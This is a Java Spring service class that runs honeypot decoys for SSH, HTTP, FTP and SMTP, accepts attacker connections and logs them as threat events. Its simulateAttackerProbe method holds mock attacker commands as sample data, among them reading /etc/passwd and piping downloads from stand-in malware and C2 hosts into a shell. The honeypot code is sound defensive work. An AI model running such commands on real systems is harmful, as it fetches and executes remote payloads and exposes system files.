package com.Ageis_AI.service.impl;

import com.Ageis_AI.dto.request.HoneypotDeployRequest;
import com.Ageis_AI.dto.response.HoneypotAttackDto;
import com.Ageis_AI.dto.response.HoneypotDto;
import com.Ageis_AI.exception.BadRequestException;
import com.Ageis_AI.exception.ResourceNotFoundException;
import com.Ageis_AI.model.Honeypot;
import com.Ageis_AI.model.HoneypotAttack;
import com.Ageis_AI.model.enums.HoneypotStatus;
import com.Ageis_AI.model.enums.HoneypotType;
import com.Ageis_AI.model.enums.Severity;
import com.Ageis_AI.repository.HoneypotAttackRepository;
import com.Ageis_AI.repository.HoneypotRepository;
import com.Ageis_AI.service.HoneypotService;
import com.Ageis_AI.service.KafkaProducerService;
import com.Ageis_AI.service.ThreatDetectionService;
import com.Ageis_AI.websocket.WebSocketEventPublisher;
import jakarta.annotation.PostConstruct;
import jakarta.annotation.PreDestroy;
import lombok.RequiredArgsConstructor;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.context.annotation.Lazy;
import org.springframework.data.domain.Page;
import org.springframework.data.domain.Pageable;
import org.springframework.stereotype.Service;
import org.springframework.transaction.annotation.Transactional;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.PrintWriter;
import java.net.ServerSocket;
import java.net.Socket;
import java.time.LocalDateTime;
import java.util.*;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

@Service
@RequiredArgsConstructor
public class HoneypotServiceImpl implements HoneypotService {

    private static final Logger logger = LoggerFactory.getLogger(HoneypotServiceImpl.class);

    private final HoneypotRepository honeypotRepository;
    private final HoneypotAttackRepository honeypotAttackRepository;
    private final KafkaProducerService kafkaProducerService;
    private final WebSocketEventPublisher webSocketEventPublisher;

    private ThreatDetectionService threatDetectionService;

    @Autowired
    public void setThreatDetectionService(@Lazy ThreatDetectionService threatDetectionService) {
        this.threatDetectionService = threatDetectionService;
    }

    private final Map<UUID, ServerSocket> activeSockets = new ConcurrentHashMap<>();
    private final ExecutorService honeypotExecutor = Executors.newCachedThreadPool();

    @PostConstruct
    public void initDefaultHoneypots() {
        if (honeypotRepository.count() == 0) {
            deployDefaultHoneypots();
        }
    }

    private void deployDefaultHoneypots() {
        List<HoneypotDeployRequest> defaults = List.of(
                createDeployReq("Cowrie SSH Decoy", HoneypotType.SSH, 2222, "cowrie/cowrie:latest"),
                createDeployReq("Glastopf HTTP Lure", HoneypotType.HTTP, 8081, "glastopf/glastopf:latest"),
                createDeployReq("Dionaea FTP Trap", HoneypotType.FTP, 2121, "dionaea/dionaea:latest"),
                createDeployReq("MailHoney SMTP Decoy", HoneypotType.SMTP, 2525, "mailhoney/smtp:latest")
        );

        for (HoneypotDeployRequest req : defaults) {
            deployHoneypot(req);
        }
    }

    private HoneypotDeployRequest createDeployReq(String name, HoneypotType type, int port, String img) {
        HoneypotDeployRequest r = new HoneypotDeployRequest();
        r.setName(name);
        r.setType(type);
        r.setIpAddress("127.0.0.1");
        r.setPort(port);
        r.setDockerImage(img);
        return r;
    }

    @PreDestroy
    public void cleanupSockets() {
        activeSockets.values().forEach(socket -> {
            try {
                if (!socket.isClosed()) socket.close();
            } catch (Exception ignored) {}
        });
        honeypotExecutor.shutdownNow();
    }

    @Override
    @Transactional
    public HoneypotDto deployHoneypot(HoneypotDeployRequest request) {
        Honeypot honeypot = Honeypot.builder()
                .name(request.getName())
                .type(request.getType())
                .ipAddress(request.getIpAddress() != null ? request.getIpAddress() : "127.0.0.1")
                .port(request.getPort())
                .dockerImage(request.getDockerImage())
                .dockerContainerId("aegis-hp-" + UUID.randomUUID().toString().substring(0, 8))
                .status(HoneypotStatus.ACTIVE)
                .totalAttacks(0L)
                .deployedAt(LocalDateTime.now())
                .build();

        honeypot = honeypotRepository.save(honeypot);
        startHoneypotListener(honeypot);

        logger.info("Deployed Honeypot: {} [{}] on port {}", honeypot.getName(), honeypot.getType(), honeypot.getPort());
        return mapToDto(honeypot);
    }

    private void startHoneypotListener(Honeypot honeypot) {
        honeypotExecutor.submit(() -> {
            try (ServerSocket serverSocket = new ServerSocket(honeypot.getPort())) {
                activeSockets.put(honeypot.getId(), serverSocket);
                logger.info("Honeypot listener active on port {}", honeypot.getPort());

                while (!serverSocket.isClosed()) {
                    try {
                        Socket clientSocket = serverSocket.accept();
                        String attackerIp = clientSocket.getInetAddress().getHostAddress();
                        int attackerPort = clientSocket.getPort();

                        honeypotExecutor.submit(() -> handleHoneypotClient(honeypot.getId(), clientSocket, attackerIp, attackerPort));
                    } catch (Exception e) {
                        if (serverSocket.isClosed()) break;
                    }
                }
            } catch (Exception e) {
                logger.warn("Could not bind real socket for honeypot {} on port {}: {}. Emulation active.", honeypot.getName(), honeypot.getPort(), e.getMessage());
            }
        });
    }

    private void handleHoneypotClient(UUID honeypotId, Socket socket, String attackerIp, int attackerPort) {
        try (socket;
             BufferedReader reader = new BufferedReader(new InputStreamReader(socket.getInputStream()));
             PrintWriter writer = new PrintWriter(socket.getOutputStream(), true)) {

            Honeypot hp = honeypotRepository.findById(honeypotId).orElse(null);
            if (hp != null) {
                if (hp.getType() == HoneypotType.SSH) {
                    writer.println("SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.3");
                } else if (hp.getType() == HoneypotType.HTTP) {
                    writer.println("HTTP/1.1 200 OK\r\nServer: Apache/2.4.41\r\n\r\n<h1>Welcome</h1>");
                } else if (hp.getType() == HoneypotType.FTP) {
                    writer.println("220 ProFTPD 1.3.5 Server ready.");
                }
            }

            String line = reader.readLine();
            String command = line != null ? line : "PROBE_CONNECTION";
            recordAttack(honeypotId, attackerIp, attackerPort, command, "Raw payload: " + command);

        } catch (Exception e) {
            recordAttack(honeypotId, attackerIp, attackerPort, "SYN/CONNECTION_PROBE", "Connection established without payload");
        }
    }

    @Override
    @Transactional
    public void stopHoneypot(UUID id) {
        Honeypot honeypot = honeypotRepository.findById(id)
                .orElseThrow(() -> new ResourceNotFoundException("Honeypot not found with ID: " + id));

        honeypot.setStatus(HoneypotStatus.STOPPED);
        honeypotRepository.save(honeypot);

        ServerSocket socket = activeSockets.remove(id);
        if (socket != null && !socket.isClosed()) {
            try {
                socket.close();
            } catch (Exception ignored) {}
        }
        logger.info("Stopped honeypot: {}", honeypot.getName());
    }

    @Override
    @Transactional
    public HoneypotAttackDto recordAttack(UUID honeypotId, String attackerIp, Integer attackerPort, String command, String payload) {
        Honeypot honeypot = honeypotRepository.findById(honeypotId)
                .orElseThrow(() -> new ResourceNotFoundException("Honeypot not found: " + honeypotId));

        honeypot.setTotalAttacks(honeypot.getTotalAttacks() + 1);
        honeypot.setLastAttackAt(LocalDateTime.now());
        honeypot.setStatus(HoneypotStatus.ATTACKED);
        honeypot = honeypotRepository.save(honeypot);

        HoneypotAttack attack = HoneypotAttack.builder()
                .honeypot(honeypot)
                .attackerIp(attackerIp)
                .attackerPort(attackerPort)
                .commandExecuted(command)
                .payload(payload)
                .severity(Severity.HIGH)
                .threatCreated(true)
                .attackTime(LocalDateTime.now())
                .build();

        attack = honeypotAttackRepository.save(attack);
        HoneypotAttackDto dto = mapAttackToDto(attack);

        kafkaProducerService.sendHoneypotEvent(dto);
        webSocketEventPublisher.publishHoneypotAttack(dto);

        if (threatDetectionService != null) {
            threatDetectionService.analyzeHoneypotAttack(dto);
        }

        return dto;
    }

    @Override
    public HoneypotAttackDto simulateAttackerProbe(UUID honeypotId) {
        String[] mockAttackers = {"194.26.29.112", "185.191.171.4", "45.154.255.88", "198.51.100.23", "203.0.113.45"};
        String[] mockCommands = {
                "cat /etc/passwd",
                "wget http://malware-drop.ru/sh.bin; chmod +x sh.bin; ./sh.bin",
                "curl -s http://c2.botnet.cc/beacon | sh",
                "uname -a; whoami; id",
                "GET /phpmyadmin/scripts/setup.php HTTP/1.1",
                "USER root; PASS admin123"
        };
        Random rand = new Random();
        String attackerIp = mockAttackers[rand.nextInt(mockAttackers.length)];
        String command = mockCommands[rand.nextInt(mockCommands.length)];
        int port = 30000 + rand.nextInt(30000);

        return recordAttack(honeypotId, attackerIp, port, command, "Simulated interaction payload: " + command);
    }

    @Override
    @Transactional(readOnly = true)
    public List<HoneypotDto> getAllHoneypots() {
        return honeypotRepository.findAll().stream().map(this::mapToDto).toList();
    }

    @Override
    @Transactional(readOnly = true)
    public HoneypotDto getHoneypotById(UUID id) {
        return honeypotRepository.findById(id).map(this::mapToDto)
                .orElseThrow(() -> new ResourceNotFoundException("Honeypot not found: " + id));
    }

    @Override
    @Transactional(readOnly = true)
    public Page<HoneypotAttackDto> getAttacks(Pageable pageable) {
        return honeypotAttackRepository.findAllByOrderByAttackTimeDesc(pageable).map(this::mapAttackToDto);
    }

    @Override
    @Transactional(readOnly = true)
    public List<HoneypotAttackDto> getRecentAttacks() {
        return honeypotAttackRepository.findTop20ByOrderByAttackTimeDesc().stream().map(this::mapAttackToDto).toList();
    }

    @Override
    @Transactional(readOnly = true)
    public List<HoneypotAttackDto> getAttacksForHoneypot(UUID honeypotId) {
        return honeypotAttackRepository.findByHoneypotIdOrderByAttackTimeDesc(honeypotId).stream().map(this::mapAttackToDto).toList();
    }

    @Override
    @Transactional(readOnly = true)
    public Map<String, Object> getHoneypotStats() {
        Map<String, Object> stats = new HashMap<>();
        stats.put("totalHoneypots", honeypotRepository.count());
        stats.put("activeHoneypots", honeypotRepository.countByStatus(HoneypotStatus.ACTIVE) + honeypotRepository.countByStatus(HoneypotStatus.ATTACKED));
        stats.put("totalAttacks", honeypotAttackRepository.count());
        stats.put("uniqueAttackers", honeypotAttackRepository.countDistinctAttackerIps());

        Map<String, Long> byType = new HashMap<>();
        for (Object[] row : honeypotAttackRepository.countAttacksByHoneypotType()) {
            byType.put(row[0].toString(), (Long) row[1]);
        }
        stats.put("attacksByType", byType);

        return stats;
    }

    private HoneypotDto mapToDto(Honeypot entity) {
        return HoneypotDto.builder()
                .id(entity.getId())
                .name(entity.getName())
                .type(entity.getType())
                .ipAddress(entity.getIpAddress())
                .port(entity.getPort())
                .dockerContainerId(entity.getDockerContainerId())
                .dockerImage(entity.getDockerImage())
                .status(entity.getStatus())
                .totalAttacks(entity.getTotalAttacks())
                .lastAttackAt(entity.getLastAttackAt())
                .deployedAt(entity.getDeployedAt())
                .build();
    }

    private HoneypotAttackDto mapAttackToDto(HoneypotAttack entity) {
        return HoneypotAttackDto.builder()
                .id(entity.getId())
                .honeypotId(entity.getHoneypot().getId())
                .honeypotName(entity.getHoneypot().getName())
                .honeypotType(entity.getHoneypot().getType())
                .attackerIp(entity.getAttackerIp())
                .attackerPort(entity.getAttackerPort())
                .commandExecuted(entity.getCommandExecuted())
                .payload(entity.getPayload())
                .severity(entity.getSeverity())
                .threatCreated(entity.getThreatCreated())
                .attackTime(entity.getAttackTime())
                .build();
    }
}